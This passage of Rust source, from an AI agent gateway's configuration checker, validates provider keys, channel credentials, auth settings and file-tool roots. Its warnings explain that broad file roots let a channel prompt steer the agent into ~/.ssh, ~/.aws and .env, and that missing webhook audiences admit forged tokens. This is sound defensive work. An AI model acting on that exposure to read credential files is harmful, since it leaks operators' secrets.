                "agent.web_search.searxng_url",
                format!(
                    "agent.web_search.searxng_url should be an http:// or https:// URL (got `{}`)",
                    sanitise_for_display(url)
                ),
            );
        }
        match ws.backend {
            Some(WebSearchBackend::Searxng) if !has_searxng_url => push_err(
                &mut findings,
                "agent.web_search.backend",
                "agent.web_search.backend=searxng but neither agent.web_search.searxng_url nor GARRAIA_SEARXNG_URL is set; web_search will not be registered".into(),
            ),
            Some(WebSearchBackend::Brave) if !config.llm.contains_key("brave") => push_warn(
                &mut findings,
                "agent.web_search.backend",
                "agent.web_search.backend=brave but there is no `llm.brave` entry; the key must then come from the vault or BRAVE_API_KEY".into(),
            ),
            _ => {}
        }
    }

    // llm.*: a provider entry whose API key resolves nowhere is skipped at
    // startup, leaving the gateway up with zero usable providers — the failure
    // mode that made `garraia init` → `garraia start` unusable. It is an Error,
    // not a Warning: the entry is present precisely because the operator wants
    // that provider, and it will not work.
    //
    // Unlike the channel loop below, this consults the credential vault too,
    // via the same chain `build_agent_runtime` walks, so `config check` cannot
    // disagree with what the gateway will actually do at boot.
    for (name, llm) in &config.llm {
        let Some(var) = crate::provider_keys::provider_key_env(&llm.provider) else {
            // Keyless (`ollama`) or unknown provider type — the unknown case is
            // reported separately below.
            continue;
        };
        if crate::provider_keys::resolve_provider_key_source(&llm.provider, llm.api_key.as_deref())
            .is_resolved()
        {
            continue;
        }
        push_err(
            &mut findings,
            &format!("llm.{name}"),
            format!(
                "provider '{name}' (type={}) has no API key and will be skipped at startup. \
                 Fix it in any one of three ways: set `llm.{name}.api_key` in config.yml, \
                 export {var}, or export {vault} to unlock the credential vault.",
                llm.provider,
                vault = crate::provider_keys::VAULT_PASSPHRASE_ENV
            ),
        );
    }

    // An `llm:` entry whose `provider` the runtime does not recognize is
    // silently dropped with `warn!("unknown LLM provider type")` at boot.
    // The keyless locals (`ollama`, `llamacpp`) have no env var in the shared
    // table, so they are whitelisted here explicitly — keep in lockstep with
    // the boot loop's arms in `garraia-gateway/src/bootstrap/mod.rs`.
    for (name, llm) in &config.llm {
        let known = crate::provider_keys::provider_key_env(&llm.provider).is_some()
            || matches!(
                llm.provider.as_str(),
                "ollama" | "llamacpp" | "echo" | "openai-codex"
            );
        if !known {
            push_err(
                &mut findings,
                &format!("llm.{name}"),
                format!(
                    "provider '{name}' has unknown type `{}` — the runtime will skip it. \
                     Did you mean one of: openrouter, openai, anthropic, ollama, gemini, \
                     mistral, deepseek, qwen, cohere?",
                    llm.provider
                ),
            );
        }
    }

    // A populated `llm:` with no `agent.default_provider` silently disables the
    // provider auto-fallback path in `build_agent_runtime`, so an unreachable or
    // rate-limited provider has nowhere to fail over to.
    if !config.llm.is_empty() && config.agent.default_provider.is_none() {
        push_warn(
            &mut findings,
            "agent.default_provider",
            format!(
                "`llm:` defines {} provider(s) but agent.default_provider is unset — \
                 provider auto-fallback is disabled. Set it to one of: {}.",
                config.llm.len(),
                {
                    let mut keys: Vec<&str> = config.llm.keys().map(|k| k.as_str()).collect();
                    keys.sort();
                    keys.join(", ")
                }
            ),
        );
    }

    // mobile.persona: plan 0042 §5.3 — suspiciously short strings are
    // flagged as Warning (valid shape, unusual content). Threshold of
    // 10 chars picks up accidental "hi" / "test" without slapping
    // every lean prompt. Security audit SEC-L: counts *Unicode
    // scalars* via `.chars().count()` so a 5-emoji persona (15+ bytes)
    // still trips the guard.
    if let Some(p) = &config.mobile.persona {
        let char_count = p.chars().count();
        if char_count < 10 {
            push_warn(
                &mut findings,
                "mobile.persona",
                format!(
                    "mobile.persona is only {char_count} chars; typical personas are multi-sentence — likely a stub or typo"
                ),
            );
        }
    }

    // storage (plan 0044): validate the object storage backend config.
    validate_storage(&config.storage, &mut findings, &push_err, &push_warn);

    // hardware (ADR 0020 / #1126): validate the MQTT transport config.
    validate_hardware(&config.hardware, &mut findings, &push_err);

    // agent.sandbox (#1225): a containment control that is silently inert is
    // worse than one that is off, because the operator stops watching.
    validate_sandbox(&config.agent, &mut findings, &push_err, &push_warn);

    // execution (ADR 0024 / #1329): env ou arquivo invalido e Error (o
    // gateway nao sobe); `pod_root` e `owners` fora de `isolated-pod` sao
    // Warning, porque sao config que o operador acha que faz algo e nao faz.
    findings.extend(validate_execution(&config.execution, env, &config.channels));
    validate_whatsapp_linked_identidades(&config.channels, &mut findings, &push_warn);

    // auth (plan 0046 §5.5): validate the non-secret JWT/refresh/metrics
    // knobs. Secret env vars remain enforced at AuthConfig::from_env.
    validate_auth(&config.auth, &mut findings, &push_err, &push_warn);
    validate_google_chat(&config.channels, &mut findings, &push_warn);
    validate_matrix(&config.channels, &mut findings, &push_warn);
    validate_openclaw(&config.channels, &mut findings, &push_warn);
    validate_signal(&config.channels, &mut findings, &push_warn);
    validate_irc(&config.channels, &mut findings, &push_warn);
    validate_line(&config.channels, &mut findings, &push_warn);
    validate_whatsapp(&config.channels, &mut findings, &push_warn);
    validate_teams(&config.channels, &mut findings, &push_warn);
    // #1436: as faixas da retencao moram em `crate::retention`, que o
    // `PATCH /admin/api/retention` tambem usa — uma regra, dois consumidores.
    findings.extend(crate::retention::memory_findings(&config.memory));
    validate_ingestion(&config.memory, &mut findings, &push_err, &push_warn);
    findings.extend(crate::retention::run_ledger_findings(&config.runs));

    // Channels: warn when a channel is enabled but its well-known token
    // env var is not set and no inline credential is present. This helps
    // operators catch the common mistake of enabling a channel without
    // providing the secret. Kept a Warning (not an Error like `llm.*` above)
    // because a disabled channel degrades one surface, while a keyless LLM
    // provider leaves the whole gateway unable to answer.
    for (name, ch) in &config.channels {
        let enabled = ch.enabled.unwrap_or(true);
        if !enabled {
            continue;
        }
        let has_inline_token = ch.settings.contains_key("bot_token")
            || ch.settings.contains_key("access_token")
            || ch.settings.contains_key("app_token");
        if has_inline_token {
            continue;
        }
        let env_var = match ch.channel_type.as_str() {
            "telegram" => Some("TELEGRAM_BOT_TOKEN"),
            "discord" => Some("DISCORD_BOT_TOKEN"),
            "slack" => Some("SLACK_BOT_TOKEN"),
            "whatsapp" => Some("WHATSAPP_ACCESS_TOKEN"),
            // #1050: sem este braco, um canal Matrix sem `access_token` saia
            // do check em silencio — `has_inline_token` ja procura
            // `access_token`, mas a falta dele nao tinha env var para nomear.
            "matrix" => Some("MATRIX_ACCESS_TOKEN"),
            // O Google Chat tem credenciais com nomes proprios
            // (`audience` + `service_account_token`) que esta checagem
            // generica nao conhece: ela procura so
            // `bot_token`/`access_token`/`app_token` para decidir se ha
            // credencial inline, e concluiria "sem token" para um canal
            // corretamente configurado. Os dois campos ficam em
            // `validate_google_chat`.
            _ => None,
        };
        if let Some(var) = env_var
            && std::env::var_os(var).is_none()
        {
            push_warn(
                &mut findings,
                &format!("channels.{name}"),
                format!(
                    "channel '{name}' (type={}) is enabled but no token found in config or env var {var}",
                    ch.channel_type
                ),
            );
        }
    }

    // #1244: agent.file_roots amplia o que as file tools do agente alcancam.
    // Uma raiz `/` ou o proprio `$HOME` devolve `~/.ssh`, `.env` e o
    // `config.yml` do gateway ao alcance de um prompt vindo de um canal — que
    // e exatamente o jail sendo desligado por configuracao.
    //
    // A env entra junto: `GARRAIA_FILE_ROOTS` **soma** raizes as da config
    // (`FileJail::from_config_roots`), e checar so o YAML deixava
    // `GARRAIA_FILE_ROOTS=/` desligar o jail sem uma palavra de ninguem.
    findings.extend(validate_file_roots(
        &config.agent.file_roots,
        &env_file_roots(),
        home_dir_for_check(),
    ));

    findings
}

/// Funcao pura: dadas as envs, qual bind `config check` pode afirmar.
/// Delegada a [`crate::bind::bind_de`], a mesma regra do boot.
fn bind_efetivo(host_da_env: Option<&str>, porta_da_env: Option<&str>) -> BindEfetivo {
    crate::bind::bind_de(host_da_env, porta_da_env)
}

/// O que um host diz sobre alcance de rede, pelo mesmo criterio do gateway
/// (`server.rs` avisa quando `bound.ip()` nao e loopback).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ExposicaoDoHost {
    /// `127.0.0.0/8`, `::1` ou o nome `localhost`: so a propria maquina.
    Loopback,
    /// Endereco nao especificado (`0.0.0.0`, `::` e grafias equivalentes):
    /// toda interface.
    TodasAsInterfaces,
    /// Um IP concreto fora do loopback (LAN, publico): alcancavel da rede.
    NaoLoopback,
    /// Nao e um literal de IP — um hostname que so o bind resolve; o check
    /// nao consegue julgar.
    Indeterminada,
}

/// Classifica o host como o gateway classificaria o socket que abriu.
/// Aceita a grafia com colchetes (`[::]`) que o `SocketAddr` aceita.
fn exposicao_do_host(host: &str) -> ExposicaoDoHost {
    let h = host.trim();
    let h = h
        .strip_prefix('[')
        .and_then(|resto| resto.strip_suffix(']'))
        .unwrap_or(h);
    // `localhost` e o unico nome que vale a pena conhecer: resolve para
    // loopback em qualquer maquina sa, e e o que muita gente escreve.
    if h.eq_ignore_ascii_case("localhost") {
        return ExposicaoDoHost::Loopback;
    }
    match h.parse::<std::net::IpAddr>() {
        Ok(ip) if ip.is_loopback() => ExposicaoDoHost::Loopback,
        Ok(ip) if ip.is_unspecified() => ExposicaoDoHost::TodasAsInterfaces,
        Ok(_) => ExposicaoDoHost::NaoLoopback,
        Err(_) => ExposicaoDoHost::Indeterminada,
    }
}

/// O valor de uma env so quando ele diz alguma coisa: vazia ou so espaco
/// conta como ausente, como no resto deste modulo. Diferenca benigna do
/// clap real: `HOST="  "` aqui vira "ausente" (cai para o default do clap),
/// mas um `garra start` de verdade passaria isso adiante e falharia no
/// parse do `SocketAddr` — nunca produz um falso "nao exposto", so um "nao
/// vi nada de errado" onde o start real teria erro de config.
fn env_nao_vazia(nome: &str) -> Option<String> {
    normalizar_env(std::env::var(nome).ok().as_deref())
}

/// Valor de env em branco (ou so espaco) nao e escolha: vale como ausente.
fn normalizar_env(valor: Option<&str>) -> Option<String> {
    valor
        .map(str::trim)
        .filter(|v| !v.is_empty())
        .map(str::to_string)
}

/// `HOST`/`PORT` do processo, lidos UMA vez por [`run_check`] e injetados no
/// nucleo puro. Antes o [`validate_com_env`] lia as duas envs por dentro, e
/// um teste que ligava `HOST=0.0.0.0` sob o `ENV_TEST_LOCK` vazava o valor
/// para qualquer teste vizinho que chamasse `validate` sem o lock: o
/// "config padrao sem erros" falhou no CI com um achado de exposicao que
/// nao tinha nada a ver com ele (#1261).
#[derive(Debug, Default, Clone)]
struct BindDaEnv {
    host: Option<String>,
    port: Option<String>,
}

impl BindDaEnv {
    fn do_processo() -> Self {
        Self {
            host: env_nao_vazia(HOST_ENV),
            port: env_nao_vazia(PORT_ENV),
        }
    }
}

/// O `$HOME` do processo, para [`validate_file_roots`]. Separado para o teste
/// poder passar um home falso sem mexer no ambiente do processo.
fn home_dir_for_check() -> Option<PathBuf> {
    std::env::var_os("HOME")
        .or_else(|| std::env::var_os("USERPROFILE"))
        .filter(|v| !v.is_empty())
        .map(PathBuf::from)
}

/// A env que **soma** raizes as de `agent.file_roots`.
///
/// Escrita aqui por extenso porque `garraia-config` nao depende de
/// `garraia-agents` (de proposito): o dono da constante e
/// `garraia_agents::tools::file_jail::ROOTS_ENV`, e
/// `garraia-gateway`, que ve os dois lados, tem um teste que impede as duas
/// grafias de divergirem.
pub const FILE_ROOTS_ENV: &str = "GARRAIA_FILE_ROOTS";

/// O campo com que um achado vindo da env e reportado.
const FILE_ROOTS_ENV_FIELD: &str = "env.GARRAIA_FILE_ROOTS";

/// As raizes declaradas em [`FILE_ROOTS_ENV`], no mesmo formato de `PATH` que
/// `FileJail::from_config_roots` consome.
fn env_file_roots() -> Vec<String> {
    match std::env::var_os(FILE_ROOTS_ENV) {
        Some(raw) => std::env::split_paths(&raw)
            .map(|p| p.to_string_lossy().into_owned())
            .collect(),
        None => Vec::new(),
    }
}

/// Uma raiz comparavel: resolvida quando o disco deixa, normalizada por
/// componentes quando nao.
///
/// A comparacao acontece **depois** de resolver porque `$HOME/../$USER`,
/// `$HOME/link-para-si-mesmo` e o `$HOME` sao a mesma raiz perigosa escrita
/// de tres jeitos, e so o `canonicalize` achata `..` e segue symlink.
///
/// `.` e `//` **nao** estao nessa lista, e a distincao importa para quem
/// mexer aqui: `Path::parent` e o `PartialEq` de `Path` comparam por
/// componente, entao `/.` ja devolvia `parent() == None` e `$HOME/.` ja era
/// `== $HOME` sem ajuda nenhuma. O `components().collect()` do fallback
/// existe so para o caso em que `canonicalize` falha (raiz ainda inexistente,
/// caminho de outro sistema num teste) — nao e ele que fecha o buraco.
fn normalizar_raiz(path: &std::path::Path) -> PathBuf {
    std::fs::canonicalize(path).unwrap_or_else(|_| path.components().collect())
}

/// Nucleo puro do aviso de raizes de file tool (#1244).
///
/// Avisa — nao e erro: um operador pode ter motivo para abrir o home inteiro,
/// e `config check` nao e quem decide isso. Mas ele tem de dizer em voz alta,
/// porque a diferenca entre "o agente le o projeto" e "o agente le a chave
/// SSH" e uma linha de YAML — ou uma variavel de ambiente.
fn validate_file_roots(
    config_roots: &[String],
    env_roots: &[String],
    home: Option<PathBuf>,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let home = home.map(|h| normalizar_raiz(&h));
    let entradas = config_roots
        .iter()
        .map(|raw| ("agent.file_roots", raw))
        .chain(env_roots.iter().map(|raw| (FILE_ROOTS_ENV_FIELD, raw)));

    for (campo, raw) in entradas {
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            findings.push(Finding {
                severity: Severity::Warning,
                field: campo.to_owned(),
                message: format!("{campo} contains an empty entry; it is ignored"),
            });
            continue;
        }
        let resolvida = normalizar_raiz(std::path::Path::new(trimmed));
        if resolvida.parent().is_none() {
            findings.push(Finding {
                severity: Severity::Warning,
                field: campo.to_owned(),
                message: format!(
                    "{campo} includes the filesystem root (`{trimmed}`) — this turns the \
                     file-tool jail off: the agent can read /etc, ~/.ssh and the gateway's own \
                     config. Point it at the project directory instead (issue #1244)."
                ),
            });
            continue;
        }
        if home.as_deref() == Some(resolvida.as_path()) {
            findings.push(Finding {
                severity: Severity::Warning,
                field: campo.to_owned(),
                message: format!(
                    "{campo} includes $HOME (`{trimmed}`) — that puts ~/.ssh, ~/.aws and \
                     any .env under it within reach of a prompt arriving from a channel. Prefer a \
                     project subdirectory (issue #1244)."
                ),
            });
        }
    }
    findings
}

/// Filtro de ruido na ingestao (#952).
///
/// Ao contrario da retencao, nada aqui apaga dado — o pior caso e uma
/// entrada gravada sem vetor. Por isso as checagens sao sobre coerencia e
/// surpresa, nao sobre perda: o operador precisa saber quando escreveu uma
/// chave que nao tem efeito, e quando escolheu um piso que vai engolir
/// conteudo de verdade.
fn validate_ingestion(
    memory: &crate::model::MemoryConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    use crate::model::INGESTION_MIN_CHARS_MAX;

    let i = &memory.ingestion;

    if i.min_chars > INGESTION_MIN_CHARS_MAX {
        push_err(
            findings,
            "memory.ingestion.min_chars",
            format!(
                "memory.ingestion.min_chars ({}) must be in [0, {INGESTION_MIN_CHARS_MAX}]",
                i.min_chars
            ),
        );
    }

    // Um piso alto nao e erro de sintaxe, e uma escolha com consequencia que
    // so aparece meses depois, quando o agente nao lembra de algo curto. So
    // avisa dentro da faixa: com o valor ja recusado acima, repetir a mesma
    // chave como aviso e ruido em cima de um erro que o operador ja leu.
    if i.filter_noise && i.min_chars > 12 && i.min_chars <= INGESTION_MIN_CHARS_MAX {
        push_warn(
            findings,
            "memory.ingestion.min_chars",
            format!(
                "memory.ingestion.min_chars ({}) is high; short facts like \"moro em SP\" \
                 (10 chars) stop getting an embedding and become findable only by text search",
                i.min_chars
            ),
        );
    }

    // Chave escrita com o filtro desligado nao tem efeito nenhum. Silencio
    // aqui vira "configurei e nao funcionou".
    let piso_padrao = crate::model::IngestionConfig::default().min_chars;
    if !i.filter_noise && (!i.extra_noise_phrases.is_empty() || i.min_chars != piso_padrao) {
        push_warn(
            findings,
            "memory.ingestion.filter_noise",
            "memory.ingestion.filter_noise=false; min_chars and extra_noise_phrases have no effect"
                .into(),
        );
    }

    // Frase em branco na lista nao casa com nada util e quase sempre e um
    // item sobrando do YAML.
    if i.extra_noise_phrases.iter().any(|p| p.trim().is_empty()) {
        push_warn(
            findings,
            "memory.ingestion.extra_noise_phrases",
            "memory.ingestion.extra_noise_phrases contains an empty entry; it is ignored".into(),
        );
    }

    if i.filter_noise && !memory.enabled {
        push_warn(
            findings,
            "memory.ingestion.filter_noise",
            "memory.ingestion.filter_noise=true but memory.enabled=false; nothing is ingested"
                .into(),
        );
    }
}

fn validate_auth(
    auth: &crate::model::AuthSection,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    use crate::model::{
        AUTH_ACCESS_TTL_MAX_SECS, AUTH_ACCESS_TTL_MIN_SECS, AUTH_REFRESH_TTL_MAX_SECS,
        AUTH_REFRESH_TTL_MIN_SECS, AUTH_SUPPORTED_JWT_ALGORITHMS,
    };

    // jwt_algorithm: only HS256 accepted today. Plan 0046 §5.5.
    if !AUTH_SUPPORTED_JWT_ALGORITHMS
        .iter()
        .any(|a| auth.jwt_algorithm.eq_ignore_ascii_case(a))
    {
        push_err(
            findings,
            "auth.jwt_algorithm",
            format!(
                "auth.jwt_algorithm=`{}` is not a recognised algorithm; expected one of {:?}",
                auth.jwt_algorithm, AUTH_SUPPORTED_JWT_ALGORITHMS
            ),
        );
    }

    // access_token_ttl_secs: must be in [60, 86_400].
    if auth.access_token_ttl_secs < AUTH_ACCESS_TTL_MIN_SECS
        || auth.access_token_ttl_secs > AUTH_ACCESS_TTL_MAX_SECS
    {
        push_err(
            findings,
            "auth.access_token_ttl_secs",
            format!(
                "auth.access_token_ttl_secs ({}) must be in [{AUTH_ACCESS_TTL_MIN_SECS}, {AUTH_ACCESS_TTL_MAX_SECS}] seconds",
                auth.access_token_ttl_secs
            ),
        );
    }

    // refresh_token_ttl_secs: must be in [60, 2_592_000] AND >= access TTL.
    if auth.refresh_token_ttl_secs < AUTH_REFRESH_TTL_MIN_SECS
        || auth.refresh_token_ttl_secs > AUTH_REFRESH_TTL_MAX_SECS
    {
        push_err(
            findings,
            "auth.refresh_token_ttl_secs",
            format!(
                "auth.refresh_token_ttl_secs ({}) must be in [{AUTH_REFRESH_TTL_MIN_SECS}, {AUTH_REFRESH_TTL_MAX_SECS}] seconds",
                auth.refresh_token_ttl_secs
            ),
        );
    } else if auth.refresh_token_ttl_secs < auth.access_token_ttl_secs {
        push_err(
            findings,
            "auth.refresh_token_ttl_secs",
            format!(
                "auth.refresh_token_ttl_secs ({}) must be >= auth.access_token_ttl_secs ({})",
                auth.refresh_token_ttl_secs, auth.access_token_ttl_secs
            ),
        );
    }

    // Cross-check: if any env var able to source the JWT secret is
    // present AND `[auth]` is populated in the file, emit an Info-ish
    // Warning so operators know the file entry is non-load-bearing for
    // the secret (secrets are env-only by design — plan 0046 §5.1).
    // We only check presence, never values. Since issue #824 the
    // canonical all-caps vault passphrase also unlocks the auth flow
    // (last fallback in `AuthConfig::from_env`).
    let jwt_env_set = std::env::var_os("GARRAIA_JWT_SECRET").is_some()
        || std::env::var_os("GarraIA_VAULT_PASSPHRASE").is_some()
        || std::env::var_os("GARRAIA_VAULT_PASSPHRASE").is_some();
    // Heuristic for "auth section is populated" — any field that
    // differs from default indicates the operator put a `[auth]` in
    // the file. Comparing against defaults avoids a false positive
    // when the file has no `[auth]` (serde `default` fills it in).
    let default_auth = crate::model::AuthSection::default();
    let auth_file_populated = auth.jwt_algorithm != default_auth.jwt_algorithm
        || auth.access_token_ttl_secs != default_auth.access_token_ttl_secs
        || auth.refresh_token_ttl_secs != default_auth.refresh_token_ttl_secs
        || auth.metrics_token_ttl_hint_secs != default_auth.metrics_token_ttl_hint_secs;
    if jwt_env_set && auth_file_populated {
        push_warn(
            findings,
            "auth",
            "env secret (GARRAIA_JWT_SECRET / GarraIA_VAULT_PASSPHRASE) is set alongside [auth] overrides; non-secret fields apply but secrets remain env-only (plan 0046 §5.1)".into(),
        );
    }

    // Cross-check: if NO env var is set, the gateway will run in
    // fail-soft mode and /auth/* + /v1/auth/* will answer 503. Surface
    // as a warning so operators see the state clearly in `config check`.
    //
    // Issue #925: the bare state was not actionable — it named neither the
    // fix nor the blast radius, so a single-user local operator could not
    // tell whether it was safe to ignore (it is). The message now answers
    // both. The `"none of GARRAIA_JWT_SECRET"` prefix is load-bearing: the
    // all-or-nothing test below asserts on that exact substring, and so does
    // `partial_auth_env_yields_all_or_nothing_warning`. Append, never rewrite.
    //
    // The blast radius is verified, not guessed: `MobileAuth`
    // (`garraia-gateway/src/mobile_auth.rs:107`) resolves the secret through
    // `AppState::jwt_signing_secret`, so `/chat` and TOTP go down with
    // `/auth/*`. The web console, `/ws`, `/v1/chat/completions`, `mcp-server`
    // and the channel adapters authenticate differently and stay up.
    if !jwt_env_set {
        push_warn(
            findings,
            "auth",
            "none of GARRAIA_JWT_SECRET, GarraIA_VAULT_PASSPHRASE or GARRAIA_VAULT_PASSPHRASE \
             is set; /auth/* and /v1/auth/* will respond 503 until one is provided. A local \
             single-user gateway can leave it unset: the web console, /ws, /v1/chat/completions, \
             mcp-server and the channels do not use it — the mobile app (/chat) and the \
             multi-tenant workspace do. Enabling them takes all four auth env vars plus \
             Postgres, not this one alone (docs/auth-config.md section 7); start with \
             export GARRAIA_JWT_SECRET=$(openssl rand -hex 32)."
                .into(),
        );
    }

    // Cross-check: `AuthConfig::from_env` is all-or-nothing over four env
    // vars. With only the JWT secret set the gateway still fail-softs and
    // BOTH /v1/auth/* and the legacy /auth/* answer 503 — previously this
    // state passed `config check` clean. Presence only, never values.
    if jwt_env_set {
        // Empty counts as missing: `validate_secrets` rejects it anyway
        // (≥32-byte / postgres:// checks), so an empty var still means 503.
        let missing: Vec<&str> = [
            "GARRAIA_REFRESH_HMAC_SECRET",
            "GARRAIA_LOGIN_DATABASE_URL",
            "GARRAIA_SIGNUP_DATABASE_URL",
        ]
        .iter()
        .filter(|name| std::env::var_os(name).map(|v| v.is_empty()).unwrap_or(true))
        .copied()
        .collect();
        if !missing.is_empty() {
            push_warn(
                findings,
                "auth",
                format!(
                    "a JWT secret env var is set but {} unset; AuthConfig::from_env is \
                     all-or-nothing, so /auth/* and /v1/auth/* still respond 503 until \
                     all four required auth env vars are provided",
                    missing.join(", ")
                ),
            );
        }
    }

    // Issue #824: the mixed-case `GarraIA_VAULT_PASSPHRASE` spelling is
    // deprecated. It still works everywhere (JWT fallback since plan 0046,
    // vault fallback since #824), but the near-identical names are a trap,
    // so nudge operators toward the canonical pair. Presence only — the
    // value comparison below never reaches any output.
    //
    // #1762: no Windows as variaveis de ambiente sao case-insensitive, entao
    // `GarraIA_VAULT_PASSPHRASE` e `GARRAIA_VAULT_PASSPHRASE` sao a MESMA
    // variavel: ler a grafia legada devolve o valor da canonica e os dois
    // avisos abaixo sairiam espurios (`--strict` viraria exit 2 numa config
    // correta). La as grafias nao sao distinguiveis, e o check nao opina.
    let grafias_distinguiveis = !cfg!(windows);
    let legacy_set =
        grafias_distinguiveis && std::env::var_os("GarraIA_VAULT_PASSPHRASE").is_some();
    let canonical_set = std::env::var_os("GARRAIA_VAULT_PASSPHRASE").is_some();
    if legacy_set {
        push_warn(
            findings,
            "env.GarraIA_VAULT_PASSPHRASE",
            "mixed-case GarraIA_VAULT_PASSPHRASE is a deprecated spelling — it still works \
             (JWT-secret fallback and credential-vault fallback), but prefer GARRAIA_JWT_SECRET \
             for auth and GARRAIA_VAULT_PASSPHRASE for the vault"
                .into(),
        );
    }
    if legacy_set
        && canonical_set
        && std::env::var("GarraIA_VAULT_PASSPHRASE").ok()
            != std::env::var("GARRAIA_VAULT_PASSPHRASE").ok()
    {
        push_warn(
            findings,
            "env.GARRAIA_VAULT_PASSPHRASE",
            "GARRAIA_VAULT_PASSPHRASE and GarraIA_VAULT_PASSPHRASE are both set with DIFFERENT \
             values: the credential vault prefers the all-caps spelling, while the JWT-secret \
             fallback prefers the mixed-case one. If that split is not intentional, keep only \
             GARRAIA_VAULT_PASSPHRASE (vault) and GARRAIA_JWT_SECRET (auth)"
                .into(),
        );
    }
}

/// As duas credenciais do canal Google Chat (#1050).
///
/// A checagem generica de token nao alcanca este canal: ela procura
/// `bot_token`/`access_token`/`app_token`, e aqui os campos sao `audience` e
/// `service_account_token`. Sem esta funcao, um canal Google Chat pela
/// metade sairia do `config check` sem um unico achado.
///
/// Os dois campos falham de jeitos bem diferentes, e a mensagem diz qual e
/// qual:
///
/// - sem `service_account_token` o canal **recebe e nao responde** — o
///   usuario manda mensagem e o silencio parece bug do bot;
/// - sem `audience` o canal e **recusado no boot**, porque todo webhook do
///   Google Chat e assinado pela mesma chave do Google e o `aud` e a unica
///   coisa que distingue esta app das outras. Um canal sem ela aceitaria um
///   token legitimo emitido para a app de outra pessoa.
fn validate_google_chat(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "google_chat" || ch.enabled == Some(false) {
            continue;
        }

        for (campo, env, consequencia) in [
            (
                "audience",
                "GOOGLE_CHAT_AUDIENCE",
                "the channel will be REFUSED at boot: without it a token issued for ANY other Google Chat app would be accepted, since every Chat webhook is signed by the same Google key",
            ),
            (
                "service_account_token",
                "GOOGLE_CHAT_SERVICE_ACCOUNT_TOKEN",
                "the channel will be skipped at boot: it could receive messages but never answer",
            ),
        ] {
            let configurado_inline = ch
                .settings
                .get(campo)
                .and_then(serde_json::Value::as_str)
                .is_some_and(|v| !v.trim().is_empty());
            // `var(..).is_ok_and(nao vazio)`, e nao `var_os(..).is_some()`:
            // `var_os` devolve `Some("")` para uma variavel definida como
            // vazia, e o boot usa `resolve_api_key`, que filtra vazio. Com
            // `var_os` o operador definiria `GOOGLE_CHAT_AUDIENCE=""`, veria
            // o check dizer "ok", e o canal nao subiria — o check estaria
            // afirmando o contrario do que o boot faz.
            if configurado_inline || std::env::var(env).is_ok_and(|v| !v.trim().is_empty()) {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "google chat channel '{name}' is enabled but has no {campo} in config or the {env} env var; {consequencia}"
                ),
            );
        }
    }
}

/// As tres credenciais do canal Microsoft Teams (#1050).
///
/// Como o Google Chat, os campos tem nomes proprios que a checagem generica
/// de token nao conhece.
///
/// O `app_id` e o que mais importa e o que menos parece: ele e a **audiencia**
/// esperada no token do webhook. Todos os tokens do Bot Framework sao
/// assinados pelas mesmas chaves da Microsoft, entao sem conferir o `aud` um
/// token legitimo emitido para o bot de outra pessoa passaria.
fn validate_teams(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "teams" || ch.enabled == Some(false) {
            continue;
        }

        for (campo, env, consequencia) in [
            (
                "app_id",
                "TEAMS_APP_ID",
                "the channel will be REFUSED at boot: it is the audience the webhook token must declare, and without it a token issued for ANY other Bot Framework bot would be accepted",
            ),
            (
                "app_secret",
                "TEAMS_APP_SECRET",
                "the channel will be skipped at boot: it could receive messages but never answer",
            ),
            (
                "tenant_id",
                "TEAMS_TENANT_ID",
                "the channel will be skipped at boot: the Azure AD token request needs it",
            ),
        ] {
            let configurado_inline = ch
                .settings
                .get(campo)
                .and_then(serde_json::Value::as_str)
                .is_some_and(|v| !v.trim().is_empty());
            // Mesma regra do `validate_google_chat`: `var_os` devolve
            // `Some("")` para variavel vazia, e o boot filtra vazio.
            if configurado_inline || std::env::var(env).is_ok_and(|v| !v.trim().is_empty()) {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "teams channel '{name}' is enabled but has no {campo} in config or the {env} env var; {consequencia}"
                ),
            );
        }
    }
}

/// O `app_secret` do canal WhatsApp (#1070).
///
/// O WhatsApp e o unico canal push que ja estava LIGADO quando a #1070 foi
/// aberta — feature no gateway, call-site no `server.rs`, rota montada — e
/// o unico sem verificacao de assinatura nenhuma. A checagem generica de
/// credencial procura `access_token` e o encontra, entao um canal sem
/// `app_secret` saia do check limpo e subia com o webhook aberto.
///
/// `app_secret` e o **app secret da app da Meta**, nao o `verify_token`: o
/// segundo e o handshake unico do `GET` no registro da URL, o primeiro
/// assina cada `POST` que chega depois. Um nao substitui o outro.
fn validate_whatsapp(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "whatsapp" || ch.enabled == Some(false) {
            continue;
        }

        for (campo, env, consequencia) in [
            (
                "app_secret",
                "WHATSAPP_APP_SECRET",
                "the channel will be REFUSED at boot: without it a forged POST to /webhooks/whatsapp is indistinguishable from a real one",
            ),
            (
                "phone_number_id",
                "WHATSAPP_PHONE_NUMBER_ID",
                "the channel will be skipped at boot and cannot reply",
            ),
        ] {
            let configurado_inline = ch
                .settings
                .get(campo)
                .and_then(serde_json::Value::as_str)
                .is_some_and(|v| !v.trim().is_empty());
            // Mesma regra do `validate_line`: `var(..).is_ok_and(nao vazio)`
            // e nao `var_os(..).is_some()`, porque o boot filtra vazio via
            // `resolve_api_key` e um check que aceita `""` afirma o contrario
            // do que o boot faz.
            if configurado_inline || std::env::var(env).is_ok_and(|v| !v.trim().is_empty()) {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "whatsapp channel '{name}' is enabled but has no {campo} in config or the {env} env var; {consequencia}"
                ),
            );
        }
    }
}

